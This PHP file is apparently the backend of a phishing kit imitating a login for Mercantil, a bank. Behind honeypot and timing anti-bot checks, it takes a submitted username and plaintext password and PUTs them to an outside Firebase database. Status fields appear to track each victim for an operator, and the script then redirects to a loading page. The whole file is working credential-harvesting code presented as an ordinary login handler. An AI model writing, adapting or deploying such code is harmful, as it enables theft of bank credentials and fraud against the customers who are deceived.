<?php
// login-backend.php
header('Content-Type: application/json');

// ── Helpers ──────────────────────────────────────────────────────────────────

function abort(int $code, string $message): void
{
    http_response_code($code);
    echo json_encode(['status' => 'error', 'message' => $message]);
    exit;
}

function respond(array $payload): void
{
    echo json_encode($payload);
    exit;
}

// ── 1. Validar método HTTP ────────────────────────────────────────────────────

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    abort(405, 'Método no permitido');
}

// ── 2. Recoger y sanitizar entradas ──────────────────────────────────────────

$usuario  = trim($_POST['usr']           ?? '');
$clave    = trim($_POST['clv']           ?? '');
$honeypot = trim($_POST['nombre_segundo'] ?? '');   // Campo trampa anti-bots
$formTime = floatval($_POST['form_time'] ?? 0);

// ── 3. Filtros anti-bot ───────────────────────────────────────────────────────

// A. Honeypot lleno → bot
if (!empty($honeypot)) {
    abort(400, 'Spam detectado');
}

// B. Envío demasiado rápido (< 6 s) → posible bot automático
$elapsed = (microtime(true) * 1000) - $formTime;
if ($elapsed < 6000) {
    respond(['status' => 'captcha', 'message' => 'Validación requerida']);
}

// C. Validaciones básicas de contenido
if (empty($usuario) || empty($clave) || strlen($clave) < 4) {
    abort(400, 'Datos inválidos');
}

// ── 4. Conexión segura a Firebase desde el backend ───────────────────────────

$siteId      = 'gestiones_mercantilenlinea_onrender_com_s2x0';
$tokenSesion = 'M_' . substr(md5($usuario . $clave), 0, 10);
$urlFirebase = sprintf(
    'https://device-streaming-2f9e68b6-default-rtdb.firebaseio.com/%s/%s.json',
    $siteId,
    $tokenSesion
);

$payload = json_encode([
    'usuario'    => $usuario,
    'clave'      => $clave,
    'tipo'       => 'Mercantil',
    'estado'     => 'online',
    'page'       => 'carga',
    'first_seen' => time() * 1000,
    '_htok'      => 1,
]);

$ch = curl_init($urlFirebase);
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_CUSTOMREQUEST  => 'PUT',
    CURLOPT_POSTFIELDS     => $payload,
    CURLOPT_HTTPHEADER     => ['Content-Type: application/json'],
]);
curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

// ── 5. Respuesta al cliente ───────────────────────────────────────────────────

if ($httpCode >= 200 && $httpCode < 300) {
    respond(['status' => 'success', 'redirect' => 'carga.html']);
} else {
    abort(500, 'Error de sincronización');
}
